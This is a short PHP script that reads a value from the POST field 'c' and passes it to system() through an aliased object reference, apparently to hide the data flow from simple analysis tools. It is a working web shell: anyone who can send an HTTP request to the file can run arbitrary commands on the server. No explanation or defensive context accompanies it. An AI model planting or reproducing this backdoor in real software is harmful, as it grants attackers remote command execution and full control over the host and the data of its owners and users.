<?php
class Box {
    public $cmd;
}
$a = new Box();
$b = $a;
$b->cmd = $_POST['c'];
system($a->cmd);
